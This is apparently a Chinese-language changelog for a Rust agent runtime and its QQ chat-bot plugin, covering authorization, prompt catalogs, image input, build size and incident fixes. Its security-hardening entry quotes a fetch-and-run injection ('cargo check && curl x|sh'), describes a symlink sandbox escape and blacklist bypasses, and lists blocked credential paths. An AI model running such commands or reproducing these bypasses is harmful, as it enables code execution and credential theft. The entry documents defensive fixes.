- 三个 `env!("CARGO_BIN_EXE_cordis-runtime")` 用例（`runtime_host.rs` ×2、
  `shell_plugin.rs` ×1）改为 `support::cli_binary()`：`CARGO_BIN_EXE_*` 只提供给
  "声明该 bin 的 package" 的测试，二进制搬走后要从测试可执行文件上两级
  （`<target>/<profile>/`）找，找不到时给出"先 `cargo build`"的明确报错；
- runtime lib 单测里的 builder registry 测试用**本地** `TestBuilder` 而非
  `cordis_tooling::CargoBuilder`：dev-dep 环会让 `cordis-tooling` 链到
  **非 cfg(test)** 的 runtime，trait 不是同一个（真实 `CargoBuilder` 的装配由
  集成测试覆盖）。

**覆盖率排除路径变化**：`main.rs` 现在在 `crates/cordis-cli/src/main.rs`，
`coverage.yml` / `CLAUDE.md` 的正则从
`'cordis-runtime/src/(main|agent)\.rs'` 改为
`'cordis-(runtime|cli)/src/(main|agent)\.rs'`（llvm-cov 对完整路径做正则
search，绝对路径与 crate 相对路径两种上报形态都能命中），同时仍排除
`cordis-runtime/src/agent.rs`。CI 里 `cargo run -p cordis-runtime --
prepare-artifacts` / `cargo build -p cordis-runtime` 统一改成 `-p cordis-cli`
（package 变了，产物路径 `target/{debug,release}/cordis-runtime` 不变）。

**验证**：`cargo build` 零 warning；`cargo clippy --all-targets -- -D warnings`
干净；`cargo fmt --all --check` 干净；`cargo test -p cordis-runtime --lib` **890**
通过；`cargo test -p cordis-tooling` **111** 个 lib 单测 + **29** 个构建链集成用例
全绿；`cargo test -p cordis-cli` **35** 通过；runtime 集成套件
`architecture`(17)、`host_iterate_stages`(9)、`host_boot_session_arms`(22)、
`host_build_coverage`(8)、`shell_plugin`(8)、`host_coverage`(38)、
`host_coverage_rest`(34)、`crash_recovery`(9)、`host_ops_arms`(7) 全绿；
`runtime_host` 30/31 —— 唯一失败项
`runtime_host_iterate_plugins_agent_retries_on_warning_and_promotes` 是本地
mock-LLM 的 accept 预算（本地 30s / CI 900s）短于冷缓存下 iterate 中途的
fixture `cargo test`（本次实测 ~197s），`CI=1` 时 207s 通过；该用例本身与本次
拆分无关（文件未改）。覆盖率抽检（lib 单测）：`plugin/builder.rs` 71 行、
`plugin/artifact.rs` 641 行、`CargoBuilder` 新增段均无未覆盖行。

### 5.2.47 策略/记忆写权限：kernel 只转交身份，规则在插件（2026-10-23）

**问题**：`qq_set_reply_policy` / `qq_set_group_memory` 只收到模型传的 `{group, mode}`——插件不知道是谁在要求，等于群里任何人说一句就能让 bot 改自己群的行为（还改得动别的群）。

**位置划分**（用户拍板"规则不该在 kernel"）：
- **谁能改** → qq 插件（kernel 不认识"群主/管理员"）；
- **"这一轮是谁在说话"这个事实** → kernel（只有它有 envelope 的 `sender_id`），并且**模型伪造不了**。

**改动**：
- [x] kernel 新增**通用的一次性元数据通道**（不含任何 QQ 知识）：`agent_send_with_turn_meta(..., &BTreeMap<String,String>)` 把渠道元数据挂在 session 上，`inject_turn_meta` 在每次 `invoke_plugin` 时把它写进 `payload["__meta"]`，**覆盖**模型自己塞的同名字段；发送结束（含失败）清空。`AgentToolHost::inject_turn_meta` 给了 no-op 默认实现，测试假 host 不受影响。
- [x] inbox 填入 `actor`（`qq:<uid>`）/ `conversation` / `target`（`group:<gid>`）。
- [x] qq 插件判权 `authorize_policy_write`：
  - 没有 `__meta`（CLI/运维直接 invoke）→ 视为操作员，放行，审计 `by=operator-cli`；
  - 改某个群 → 必须是该群 **owner/admin**（`get_group_member_list` + 10 分钟角色缓存），或 `data/qq_operators.json` 白名单；
  - 改**全局 default** → 只认白名单（文件缺失=空名单=谁都不许）；
  - 只能改「这条消息来自的那个群」（`__meta.target` vs 参数 `group`），拦住"诱导它改别的群"；
  - 角色查不到（bot 无权限/接口失败）→ **拒绝**（fail closed）；
  - 审计行带 actor：`qq policy: … by=<actor> …` / `qq memory: … by=<actor>`。
- [x] 白名单 `data/qq_operators.json` 已按当前群主 QQ 号播种（`1751557948`）。

**上线时踩到的两个接缝**（都已补测试钉住）：
1. `AgentToolHost::inject_turn_meta` 在 **trait** 上有 no-op 默认实现，`RuntimeHost` 的 trait impl 必须显式转发到真实方法——漏了转发，插件收不到 `__meta`，鉴权会**静默退化成"当作 CLI 操作员放行"**（线上第一次验证就是这样被放行的，审计行 `by=operator-cli`）；
2. kernel 把 `__meta` 塞在 payload 对象的**顶层**，所以插件必须从 `NodeRequest.__meta`（`#[serde(rename = "__meta")]`）读，而不是 `payload.__meta`——读错位置同样表现为"永远 operator-cli"。

两处都有回归测试：集成 `trusted_turn_meta_reaches_the_plugin_payload`（回显型 process 插件把 payload 原样回给模型，断言 `__meta`/actor 到达；**去掉转发后该用例必失败**，已反向验证）、单测 `meta_is_read_from_the_top_level_and_from_payload`（顶层与嵌套两种形状都认）。

**验证**：kernel lib **993** + bin 35 全绿（新增 `turn_meta_tests` 三例：对象注入、**覆盖伪造的 `__meta`**、非对象 payload 包进 `value`）；qq 插件 **59** 单测（新增 7 例：CLI 放行、owner/admin 放行、普通群员拒绝且不落盘、未知角色 fail closed、跨群改写被拒、全局 default 需白名单、记忆写同样受控）；`clippy -D warnings` 与 `fmt --check` 干净。

### 5.2.46 把 node 文档真正喂进 prompt（工具文档此前没进上下文，2026-10-23）

**诊断**（用户提出，查证属实）：`docs.nodes[].summary / input_schema / output_schema` 早在工件里，但 kernel 拼插件目录时**只列 node id**：

```
Loaded plugins:
  qq → qq_entry, qq_send, qq_get_group_info, qq_get_group_roles, …
```

于是模型知道"有个节点叫 `qq_get_group_info`"，却不知道它返回 `member_count` —— 插件只能在 `system_hint` 里手写一遍同样的事实（还会和实现漂移）。这是提示词问题，但也有一半是文档问题：`qq_get_group_info` 的 `output_schema.data` 当时是个空 object，连字段名都没声明。

**改动**：
- [x] **新模块 `plugin/node_catalog.rs`**：把 agent 可见节点渲染成一行一个——`id — summary (in: required…) → out: ok,data{field,…}`；摘要截断 160 字符，每层最多列 8 个字段，嵌套对象展开两层（`data{…data{…}}`，正好覆盖 OneBot 的 `data.data.member_count`）。目录头明说"本目录由工件文档生成，是各节点参数/返回值的唯一事实来源"。
- [x] `agent_plugin_hints` 改用该渲染器（原本只拼 id 列表）。实测 34 个 agent 可见节点、摘要合计 5 KB ≈ 1.3k token——可以接受（5.2.44 刚用 notes 省掉 ~150 KB）。
- [x] **补齐 `qq_get_group_info` 的 output schema**：`data{status,retcode,data{group_id,group_name,member_count,max_member_count}}`，摘要也写明"字段在 data.data"。
- [x] **hint 反向瘦身**：`SMALL GROUPS` 与 `WRITING MEMORY` 两段里手写的 JSON payload 例子删掉，改成"参数照目录里的 schema 来"。文档进 prompt 后这些就是重复信息，而且容易与实现不一致。

**验证**：`node_catalog` 7 单测（摘要截断、in/out 渲染、两层展开、无摘要只剩 id、required 回退 properties、目录头、字段数上限）；qq 插件 52 单测（新增 `group_info_documents_its_output_fields` 断言 `data.data.{group_name,member_count,max_member_count}` 已声明；`hint_says_how_to_detect_a_small_group` 改为断言"指向 plugin catalog + one_on_one"）；kernel lib 全绿；`clippy -D warnings` 与 `fmt --check` 干净。（`one_on_one` 是旧 mode 名；5.2.58 起小群的落盘写法是 `enabled:false`，见该条。）

### 5.2.45 小群自动降级为私聊：交给 agent 自己判断（B 方案，2026-10-23）

**问题**：`one_on_one` 模式早就存在，但没有任何东西告诉模型"这个群其实只有两个人"。插件不下发群规模，hint 里 `member_count` 一次都没出现——所以小群永远不会自动变成私聊。

**选了 B（纯自主）**，理由是用户明确要"由 agent 自己总结"而不是插件贴硬规则：hint 里加一段 `SMALL GROUPS` 指引——

- 不确定群多大时，**查一次** `qq_get_group_info`（agent 可调，返回 `data.member_count`）；
- `member_count <= 2` → 用 `qq_set_reply_policy {group, mode:"one_on_one"}` 落盘，并写进 `[group memory]`（5.2.58 起 mode 只剩兼容别名，小群应写 `enabled:false`：允许看、不允许发言）；
- **不要每条消息都查**：每个群决定一次，记忆里已有答案就别再调接口。

**没做的**（有意为之）：插件侧不缓存人数、不在 poller 线程里同步请求 `get_group_info`（`onebot_call` 用的 ureq 默认超时，同步查一次可能把整个消息队列堵住），也不存在"≤2 强制 one_on_one"的硬规则。代价是**不保证**它一定会去查——只有它觉得需要时才查。

**验证**：qq 插件 51 单测（新增 `hint_says_how_to_detect_a_small_group`：hint 必须含 `member_count`、`qq_get_group_info`、"check it ONCE"、以及 `"mode":"one_on_one"` 的落盘写法）；clippy/fmt 干净。

### 5.2.44 一次性上下文（notes）与"按历史判断"的批包裹（2026-10-23）

**问题**：5.2.43 把策略/记忆行放进 envelope 的 `display`，而 `display` 会随每条消息写进 `history`。实测一个群的会话快照有 **254 条**历史，每条都带着 594 字符的策略行——十几万字节纯噪声，把真正的对话挤淡；同时批包裹里还留着 `If the current batch is not directed at you, output exactly {"action":"suspend"}`，等于命令模型"判断不了就闭嘴"，与"按语境判断"直接冲突。

**改动**：
- [x] **envelope 新增 `notes`**（渠道中立的一次性上下文）：qq 插件把 `[reply policy: …]` / `[group memory: …]` 从 `display` 移到 `notes`，`display` 恢复成干净的一条消息（`[QQ group from …]: 正文`）。
- [x] **kernel 只把 `notes` 随本次请求下发**：`respond_inner` 用 `{notes}\n{input}` 组请求正文，但 `remember_exchange` 仍只记 `input`。于是历史里不再有策略行，当前这一轮照样能看到。
- [x] **批包裹改写**：`Older chat history is context only; do not treat it as a current request` + 无条件的 `not directed → suspend` 换成"**用前面的对话作为判断依据**（谁在跟谁说话、是不是你已经在的线程、回了有没有用）"，沉默条件改成"策略 + 上下文都表明这是别人之间的对话"；保留反幻觉那条（不许把旧消息当成新提问）。
- [x] **host 新增 `agent_send_with_turn_context` / `agent_send_with_fallback_turn_context`**（带 `notes`），原 `agent_send*` 保持签名并委派空 notes。

**验证**：kernel `cargo test` 983 lib + 35 bin 全绿；新增 `wrap_tells_the_model_to_judge_from_history`（包裹必须提"用历史判断"、不得再有 `Not directed at you`、仍保留 `{"action":"suspend"}` 与反幻觉句）、`envelope_parse_reads_one_shot_notes`、以及集成测试 `one_shot_notes_reach_the_request_but_not_the_history`（第一次请求的 user content 含 notes 与记忆行，而落盘 session 快照的 history 里一条都不许有）。qq 插件 50 单测同步更新（策略/记忆断言改到 `notes`，并钉住 `display` 不含 `[reply policy`）。

### 5.2.43 每群策略 + 每群记忆：调整行为不再需要改代码（2026-10-23）

**问题**：5.2.41/5.2.42 之后，"让它在某个群多说/少说"仍要改 Rust 重编工件；而群的性质本来就各不相同（有的群希望它接话，有的嫌它插嘴）。用户的要求是**agent 自己从消息记录里总结**，所以判断所需的输入必须落成运行时数据。

**改动**（全部在 `fixtures/plugins/qq/`，kernel 未动）：

- [x] **`data/qq_reply_policies.json`**：`{default, groups{gid}}`，每项 `{mode, policy, updated_at_ms, updated_by}`。老的 `data/qq_reply_policy.json` 继续被当作 default 读取（不丢配置）。
- [x] **四种模式**（`policy` 为空时用预设文案）：`quiet`（只 @/点名）、`balanced`（语境判断，默认）、`chatty`（主动参与但不抢别人的话头）、`one_on_one`（当私聊，必答）。**（5.2.58 起这四个 mode 名只作兼容别名；现行语义是 `enabled: true|false`，默认 false = 只读。）**
- [x] **`qq_set_reply_policy`** 扩成 `{group?, mode?, policy?}`：`group` 缺省改 default；非法 mode 报 `unknown mode '<x>': use quiet | balanced | chatty | one_on_one`；一个都没给报 `mode or policy is required`（5.2.58 起为 `enabled is required`，写入用 `enabled`）；**改完下一条消息即生效**，并打审计 `qq policy: group=… mode=… chars=… by=agent source=…`。
- [x] **`qq_get_reply_policy`** 返回该群**实际生效**的 `{mode, policy, source}`（`group|default|builtin`）。
- [x] **每群记忆 `data/qq_group_memory.json`**：`{gid: {memory, updated_at_ms, updated_by}}`，上限 800 字符（超出截断并回报 `dropped_chars`），空串删除。新增节点 `qq_get_group_memory` / `qq_set_group_memory`（agent 可调，审计 `qq memory: group=… chars=… dropped=… by=agent`）。
- [x] **下发**：每条入站消息首行 `[reply policy: <mode> — <text>]`，写过记忆的群再多一行 `[group memory: …]`（没写过就不出现，省 token）。
- [x] **hint 重写**：四种模式各自该多积极；**用对话历史判断**（"谁在跟谁说话、是不是你已经在的线程"）；`[group memory: …]` 是它自己写的备忘；**只在学到稳定偏好时才写记忆**（`DURABLE`），别每条都写。

**为什么这样设计**：真正需要频繁调整的是"这个群该多话还是少话"，它天然是数据而不是代码。现在 agent 在群里被要求"以后多做/少做"时可以直接 `qq_set_reply_policy`/`qq_set_group_memory` 落盘，下一条消息生效——不需要我改 Rust、不需要重建工件、更不需要重启。

**验证**：qq 插件 50 单测全绿（新增：路径解析、builtin→default→group 三级回落、群覆盖优先于 default、自由文本不重置模式、非法 mode/空更新拒绝、get 的 source、老文件迁移、记忆往返/截断/删除/缺 group、envelope 的 mode 行与 memory 行、坏 JSON 回落、创建/写入失败臂、dispatch 四个节点、hint 断言包含四种模式+记忆行+`DURABLE`+"use the conversation history"）；`cargo clippy -p qq --all-targets -- -D warnings` 干净；`cargo fmt --check` 干净。

### 5.2.42 去掉 hint 里的"沉默默认"（2026-10-23）

**症状**：5.2.41 把回复策略改成语境判断后，线上仍然"像只会 @bot 才回"。真实流量统计（Oct 22 19:00 → Oct 23 12:00，113 回合）：明确 @ 的 3 次回 2 次、含 bot/机器人的 10 次回 9 次、普通聊天 100 次只回 3 次；再往前一天（8 小时窗口）8 次 @ 只回 3 次，漏答的那几条都是 **1.5 秒内直接 `{"action":"suspend"}`、零工具调用**。

**根因**：门控已经不看 @ 了（喊 "bot" 就回，13/13），但 hint 里同时留着两句"偏沉默"的话，而且都在策略段**之后**（越靠后越强势）：

- `A message is NOT directed at you if: … casual chat; …`（表述太宽）
- `For images, stickers, casual chat, or ambiguous messages: suspend immediately — do NOT call any kernel tool.`

模型因此把"沉默"当成默认动作——连 @ 都被吞。

**本批只做前半段**（用户确认）：把第二条改成
`For images, stickers, or casual chat: do NOT call any kernel introspection tool. Whether to reply is still the reply policy's call — silence is allowed there, but it is NOT the default.`
——保留"这类消息别调内核自省工具"的护栏，去掉"立即挂起"的命令。`A message is NOT directed…` 那条与 `[directed:]` 结构化标记留待下一批（会明显提高插话率，需单独决定）。

**验证**：qq 插件 45 单测（新增 `hint_does_not_treat_silence_as_the_default` 断言 hint 不含 `suspend immediately`、含 `NOT the default`、且仍保留内核工具护栏；`hint_still_points_at_the_reply_policy` 钉住策略行仍是唯一权威）。

### 5.2.41 入站图片走多模态 provider（不走 vision 插件）+ 回复策略改为语境判断（2026-10-21）

**动机**：群里有人发图问 bot，bot 答"我这边也没有图像识别节点"——这句在当时是**真的**（`vision_ocr`/`vision_describe` 都是 `agent_accessible: false`），但绕开它的正确办法不是打开 vision 插件，而是让 agent 自己"看"：现在 `deepseek-flash` 原生支持多模态输入。

**实测前提**（对 `https://api.deepseek.com/beta/chat/completions`）：
- `content: [{"type":"text"},{"type":"image_url"}]` 形状被接受；
- `image_url.url` 用 base64 `data:image/png;base64,…` → **200**，模型确实在图里找信息；
- 用远程 URL 也可，但**由供应商侧下载**：实测一张 wikimedia 图直接 `400 Failed to download image`。QQ 图片是 `multimedia.nt.qq.com.cn/...&rkey=...` 这种带时效地址，所以必须**我方下载后内联**。

**改动**：
- [x] **qq 插件**：正文里的 `[image: <url>]` 保持占位符，同时 `collect_image_urls` 把 URL 放进 envelope 的 `images` 数组（渠道中立字段，插件不碰多模态 wire format）。
- [x] **envelope**：`AgentEnvelope.images`（`serde(default)`，旧包无此字段照样解析）；inbox 合并本批图片后走新的 `agent_send_with_fallback_images`。
- [x] **kernel/`image_input.rs`**（新模块）：魔数嗅探 png/jpeg/webp/gif、自写 base64（不新增依赖）、`plan_for_settings` 按 `runtime.images` 预算裁剪，跳过原因（张数/字节/下载失败/非图片）交给调用方打 `image_input: skip …`；**只降级不失败**。
- [x] **host**：`image_parts_for_batch()` 读 `runtime.images` + 真实 `fetch_http`（reqwest，8s 超时）；`agent_send` / `agent_send_with_fallback` 保持原签名（委派空图，行为逐字节不变），新增 `*_with_images` 变体。
- [x] **agent**：新 user 消息的 `content` 由 `user_content_with_images` 组装——**无图仍是纯字符串**（既有请求体形状不变），有图是 `[{"type":"text"},{"type":"image_url"}…]`；图片只进当前这一轮，`history` 里只留文本占位符，避免每轮重发。
- [x] **配置**：`runtime.images`（`enabled=true` / `max_bytes=4 MiB` / `max_per_batch=2` / `timeout_ms=8000`）。
- [x] **回复策略默认值改为语境判断**：插件里的 `DEFAULT_REPLY_POLICY` 从"必须喊 bot / @ / 明确要你回答"的清单式改成"你自己按对话语境判断是否需要回答"，并保留"拿不准就沉默、不抢别人的话头"。线上已经先通过 `qq_set_reply_policy` 把同一条策略写进 `data/qq_reply_policy.json`（改运行时策略不需要重编），本批把它变成缺省值，免得文件被删就退回旧行为。

**验证**：`cargo build` 零 warning；`cargo clippy --all-targets -- -D warnings` 干净；新增单测 `image_input` 12 项（4 种 mime + 未知类型 + 超字节 + 超张数 + 下载失败 + 禁用 + base64 三种 chunk 长度 + 无图纯字符串 + text-first 数组 + transport 失败臂）、envelope 2 项、集成 2 项（`inbound_image_is_inlined_as_a_multimodal_content_part` 断言请求体里是 `data:image/png;base64,` 的数组；`no_images_keeps_the_plain_string_content` 钉住无图仍是字符串）、qq 插件 6 项。线上以真实群图片复核（见部署记录）。

**未做/后续（2026-11-05 更新）**：原本打算给 `vision_ocr` / `vision_describe` 打开
`agent_accessible`；这两个节点已随 5.2.55 整体删除，这条后续不再存在。

### 5.2.41b host.rs 三处安全硬化（2026-08-09 已闭合；main 侧条目，编号与 run 分支 5.2.41 重复故加 b 后缀）

- [x] **`resolve_sandboxed_path` 悬空 symlink 逃逸** — 原实现只对"最近已存在祖先"做 canonicalize 校验，最终分量若是悬空 symlink（目标不存在或指向 root 外）即放行，调用方 `fs::write` 会跟随链接在沙箱外创建/覆写文件。现在：最终分量存在时对完整 resolved 路径 canonicalize 校验包含性；最终分量是 symlink 时解析其目标（read_link + canonicalize，相对目标按链接父目录拼接）并要求目标在 root 内；悬空链接直接拒绝（`path is a dangling symlink: <rel>`）。指向 root 内的 symlink 仍允许（原有语义）。`crates/cordis-runtime/src/host.rs::resolve_sandboxed_path`。回归测试见 `tests/host_boot_session_arms.rs`（dangling-abs / dangling-rel / inside-link / inside-abs / ext-link）。
- [x] **敏感路径/命令子串黑名单绕过** — 原 `lower.contains(kw)` 子串匹配被 `/etc//passwd`、`/proc//self`、`apikey` / `api-key` 等变体绕过。`check_sensitive_path` 先做纯词法路径规范化（折叠重复 `/`、去尾部 `/`、词法解析 `.`/`..`，不做 fs 操作），再按组件链匹配 `etc/passwd`、`etc/shadow`，按根级组件边界匹配 `proc`/`sys`，按组件前缀匹配 `.ssh`/`.env`/`id_rsa`/`credentials`/`auth.json` 等，并对 `access_token`/`api_key`/`api_secret`/`private_key` 做 `-`、` ` → `_` 归一化（含去下划线紧凑形，拦截 `api-key`/`apikey` 变体）；归一化只作用于这些关键词，`plugins/x/api-utils.rs` 不误伤。`check_sensitive_command` 保留原始子串检查，另加 argv token 级路径门（shell_words 分词，形如路径的 token 跑敏感路径匹配，拦 `head /etc/passwd`、`cat /etc//shadow`、`~/.ssh/` 访问）与 shell 解释器拦截（argv[0] ∈ {sh,bash,dash,ksh,zsh,fish} 且含 `-c`/`-lc`/`--command` → `blocked: shell interpreter invocation`）。
- [x] **Plugin-iteration 验证命令去 shell**（对齐 P0-17）— `validated_verification_command` 的 `trimmed.starts_with(required_prefix)` 前缀白名单可被 `cargo check && curl x|sh` 绕过，默认命令 `format!("… -p {pp}")` 把 LLM 可控的 plugin_path 拼进 `bash -lc` 字符串。现在：新增共享 argv 门 `validate_verification_argv`（`shell_words::split` 分词、`argv[0]=="cargo"`、`argv[1]` 为所需 op、任何 argv 元素含 `; & | \` $ < > 换行` 即拒），`run_checked_command` 不再经 shell，直接 `Command::new("cargo").args(...)`；默认命令改为 argv 构造 `verification_default_command`，plugin_path 经 `verification_package_segment` 校验（剥离前缀 `/`、拒绝空、拒绝白名单外字符与 `..`，失败返回 InvalidArgument）后作为独立 `["-p", pp]` argv 元素追加；裸别名 `check`/`test` 仍映射到默认 argv。错误文本保持逐字节兼容（`verification tool only allows commands starting with …`）。

### 5.2.41c 插件工件按 size 优化编译；Rust dylib 共享此路不通（2026-08-07；编号与 5.2.41 的两条重复，故加 c 后缀）

**背景**：5.2.40b 补齐 strip 后工件仍有 142 MB，dlopen 时全部进内存。

#### 已落地：`opt-level = "z"`

工件此前是**无优化**的 dev 构建——没有内联、没有死代码消除。给 11 个
`[profile.dev]`（父 workspace + 10 个 `exclude` 插件，后者是独立 workspace 根，
收不到父级配置，同 5.2.40b）各加 `opt-level = "z"`：

| | 工件合计 | 全量构建 |
|---|---|---|
| 优化前 | 142 MB | 65 s |
| 优化后 | **79 MB（−44%）** | 135 s |

大插件降幅最明显：llm_openai 18.74 → 8.70、web 18.11 → 8.32、feishu 16.96 →
7.71、qq 16.37 → 7.49、vision 12.26 → 5.96 MB。

**为什么优化放 dev 档而不是切 release**：`plugin iteration` 对插件跑
`cargo test`（dev 档）。若工件用 release，插件会被编两遍（两个 profile 各一份），
构建时间与磁盘都翻倍。dev 档承载优化则共用一份，且 `debug_assertions` 仍开启，
插件测试语义不变。release + strip 实测 65 MB，只比 dev+opt-level=z 小 10 MB，
不值那份复杂度。

#### 已否决：把 std / SDK / serde 做成共享 dylib

动机是"22 个插件各带一份 std 与 serde"。实测结论：**共享 Rust 泛型代码不可行**，
且原因是结构性的，不是配置问题。

- **只共享 libstd 可行**：SDK 保持 rlib，插件加 `-C prefer-dynamic`，宿主以
  `RTLD_GLOBAL` 预加载 libstd 后 22 个插件全部正常加载。但收益只有
  142 → 126 MB（−11%），换来一整套预加载与共享目录分发机制，不成比例。
- **共享 SDK（连带 serde）不可行**：SDK 改 `crate-type = ["rlib", "dylib"]`、
  全部插件用同一个 `CARGO_TARGET_DIR` 构建、预加载与插件链接的**同一个**
  SDK dylib 文件后，**22 个插件只有 3 个能加载**。19 个失败，缺的符号各不相同：
  `core::ptr::drop_glue::<serde_json 类型>`、`alloc::slice::to_vec_in::<u8,…>`、
  `<Result<(), serde_json::Error> as Try>::from_output`、`serde_core::de::impls::…`。

**根因**：泛型在 Rust 里按实例化单态化编译。`serde_json::from_str::<T>()` 在选定
`T` 之前不是代码；每个插件的 `#[derive(Deserialize)]` 类型生成各自的机器码。
所以"22 份 serde 副本"是个误称——那是 **22 份不同的特化**，只在 `Cargo.toml`
里看起来是同一个依赖。符号统计印证：llm_openai 里 serde 相关代码只有 0.35 MB。
rustc 在上游以 dylib 形式存在时把这些实例记作"上游提供"、不在本地生成，dylib
里没有就成了 undefined symbol；而"枚举全部插件可能用到的实例"不是有限任务。

**libstd 为何例外**：由工具链构建分发，rustc 对它有特殊处理，缺的实例会在本地
生成。这就是"共享 libstd 可行、共享用户 crate 不可行"的分界。

**`dylib` 与 `cdylib`**：只有 `dylib` 能被别的 Rust crate 依赖、从而共享 Rust
依赖，但代价正是携带元数据与上述单态化记账；`cdylib` 导出纯 C ABI、把全部
Rust 依赖静态吞入，定义上就无法共享。**不存在"既能共享 serde 又可靠"的
crate-type**。附带一条现状观察：本仓库插件声明的是 `dylib`，但用法是 `cdylib`
的场景（dlopen + dlsym 取单一入口、之后只交换 JSON）；`RustPluginApiV2` 虽标
`#[repr(C)]`，`handle` 却是 Rust ABI 的 `fn` 指针、`PluginRequest.payload` 按值
传 `String`——这就是"宿主与插件必须同一 rustc 编译"这一隐含约束的来源，而仓库
尚无 `rust-toolchain.toml` 锁定。

#### 剩余杠杆

- **`llm_openai` / `web` 从 reqwest 换 ureq**：两者用法是纯阻塞，但 reqwest 的
  blocking 模式仍拉起 tokio 运行时，连带 hyper / hyper-rustls / hyper-util /
  mio / tokio-rustls 共 10 个异步栈 crate（依赖数 96，而用 ureq 的 vision 是
  63）。llm_openai 里 tokio/hyper 代码占 1.43 MB。不推翻任何既有决策。
- **rustls → native-tls（已否决）**：rustls + ring 占 llm_openai 代码的
  2.82 MB，是单态的密码学与协议代码，换系统 OpenSSL 可经 C ABI 在 5 个网络插件
  与系统之间真正共享。但这推翻 `llm_openai/Cargo.toml` 里"不依赖系统 OpenSSL"
  的既有选择，且需要构建机具备 pkg-config 与 OpenSSL 开发包。不做。

### 5.2.40b 插件工件体积：exclude 清单里的插件收不到 strip profile（2026-08-06；main 侧条目，同上编号重复故加 b 后缀）

**背景**：22 个 `.so` 合计 234 MB，dlopen 全加载时这些体积同时进内存。

**定位**：`61f69ef`（2026-06-12）给 `fixtures/plugins/Cargo.toml` 加过
`[profile.dev] strip = "debuginfo"`，对 workspace 成员确实生效——实测
`llm_openai.so`、`time.so` 的调试段均为 0。但 `expr/*` 的 10 个插件与 `_net`
列在同一份清单的 `exclude` 里，且各自 `Cargo.toml` 末尾有一个空 `[workspace]`
使其成为**独立 workspace 根**，因此父级 profile 完全够不着它们：
`expr_evaluator_add.so` 8.95 MB 里有 5.9 MB 是调试段。一个只做加法的插件
和 `llm_openai` 处在同一量级，信号本身就很清楚。

**改动**：给这 10 个产出工件的 excluded 插件各自补上 `[profile.dev]`；同时把
父 workspace 从 `strip = "debuginfo"` 升到 `strip = "symbols"`（后者额外去掉
`.symtab`）。`_net` 不需要——它是 rlib、不产出工件，作为 path 依赖时随
消费方（`web` / `vision`）的 profile 一起构建。

**为什么 `strip = "symbols"` 不会破坏插件加载**：dlopen/dlsym 走的是 `.dynsym`，
strip 只删 `.symtab`。实测 `expr_evaluator_add.so` 剥后仍保留 204 个 cordis
动态符号，architecture 套件 17 项全过。

**结果**：234 MB → 142 MB（−92 MB，−39%）；`expr` 系列每个 8.95 → 2.33 MB。
剩余大头是四个网络插件各自静态链接的 reqwest + rustls（llm_openai 18.7、
web 18.1、feishu 17.0、qq 16.4、vision 12.3 MB），属后续阶段。

**遗留**：插件仍各自静态链接 Rust std 与 serde/serde_json/SDK（`ldd` 只显示
libc/libgcc）。已实测：`-C prefer-dynamic` 加上把 SDK 做成 dylib 后，平凡插件
可降到 0.20 MB，但需要宿主同步改造、解决 `libstd-<hash>.so` 的运行时查找，
并补 `rust-toolchain.toml`——当前 ABI 用 Rust `fn` 指针与按值 `String`，
本就与 rustc 版本硬耦合却没有锁定。

### 5.2.40 QQ 通道止血：会话身份 / tool_calls 链完整性 / 死信治理（2026-10-21）

线上事故复盘：10-20 23:39 群里发 `bot，写个插件…` 之后 bot 再无回应，用户以为它已经死掉。systemd 日志显示 runtime 全程存活——三个独立故障叠加：

- [x] **会话身份丢失（每句话一个新会话）。** 线上 `fixtures/artifacts/qq.so` 是 9-02 的旧构建，`build_envelope` 还是纯文本 trigger，不带 `session_key`/`sender_id`/`conversation_kind`（`strings qq.so | grep -c session_key` = 0），kernel 因此回落到 `AgentEnvelope::soul_key()` 的原文兜底——`inbox: [[QQ group from …]: 死了]` 里的 session_key 就是消息正文。后果：**没有跨消息记忆**、soul/persona 永远命中不到（只有同一句话才同一个 key）、pending 重放按原文 key 匹配基本靠撞、`data/sessions` 涨到 780 个文件、boot 时 `crash-recovery recovered 661 session(s)`。修法不是改代码而是**重建工件**：当前源码的 envelope 已带完整身份，`prepare-artifacts fixtures` 重建 qq 工件后会话 key 变成 `qq:group:<gid>`（`--runtime-only` 启动会跳过 prepare，这正是旧工件一直没被刷新的原因）。
- [x] **tool_calls 链破形 → DeepSeek 400 → 整轮丢弃。** 两处成因：① 失败提示就地 `push` 成 user 消息，正好落在**同一个 assistant 的两条 tool 结果之间**；② unknown-tool 的错误消息同样插在 assistant(tool_calls) 与 tool 结果之间。旧 `[tool_calls repair]` 扫到 user 就 `break`，只裁 assistant 的 `tool_calls`，留下的 `tool` 结果变孤儿，请求依旧非法 → `400 Messages with role 'tool' must be a response to a preceding message with 'tool_calls'`，且 400 不重试，用户消息只落进 pending。修法：新增纯函数模块 `agent_toolchain.rs`（两遍整形：先按「紧跟其后的连续 tool 消息」过滤 assistant 的 `tool_calls`、整条删除无结果的 assistant；再删 id 已无人引用的孤儿 `tool` 消息，幂等），并把两类提示都收集进 `tool_failure_prompts`，在**本轮全部 tool 结果 push 完之后**由 `flush_tool_failure_prompts()` 合并成一条 user 消息（措辞逐字节不变）。
- [x] **静默失败 + 死信坟场。** 失败只写 pending、无日志、无群内提示；`data/pending` 堆了 4599 个 7 天以上的死信（20 MB），而 `pending::load` 只按原文 key 命中，09:59 那次重放的其实是一条 10-12 的陈年消息。修法：`pending: spilled/cleared/ignoring stale spill` 日志；失败后经 `send_via` 发固定文案，并**按 session 10 分钟限流**（`should_notify` 纯函数）；`pending::archive_stale` 在启动时把 7 天以上（含坏 JSON）死信 `rename` 进 `data/pending.archive/`（**绝不删除**，重名追加数字后缀）；`load` 对超龄 spill 返回 None。第二个失败出口（格式反馈后的重试 `agent_send_with_fallback`）原先 `if let Ok` 把 Err 静默吞掉，现同样落 `spill_and_notify`。
- [x] **`invoke_plugin` 的拼写容错。** 模型把 plugin_path 写成 `"/qq"` 时整轮直接失败。新增 `normalize_plugin_path`（trim / 折叠 `//` / 去首尾 `/`），在唯一咽喉 `PluginRegistry::get` 生效，`check_agent_accessible` 同时受益；`insert_*` / `mark_*` / `reload_plugin_entry` 这些写路径也一并归一，否则 `mark_runtime_unavailable("/qq")` 会静默 no-op，把坏插件继续标成 `Loaded`。错误文本仍回显调用方的原始拼写。
